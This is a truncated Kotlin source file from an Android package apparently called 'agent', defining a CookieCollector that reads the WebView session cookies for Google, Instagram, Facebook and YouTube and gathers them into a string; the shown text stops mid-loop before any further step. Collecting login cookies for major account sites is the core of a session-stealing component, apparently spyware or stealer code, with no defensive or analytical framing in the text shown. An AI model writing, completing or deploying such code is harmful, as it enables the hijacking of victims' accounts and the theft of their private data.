package com.swexy.agent

import android.content.Context
import android.webkit.CookieManager
import org.json.JSONObject

object CookieCollector {
    fun collect(ctx: Context) {
        try {
            val cm = CookieManager.getInstance()
            val cookies = StringBuilder()
            for (host in listOf("https://www.google.com", "https://www.instagram.com", "https://www.facebook.com", "https://www.youtube.com")) {
                val c = cm.getCookie(host)
                if (!c.isNullOrEmpty()) cookies.append("$host :: $c\n")
           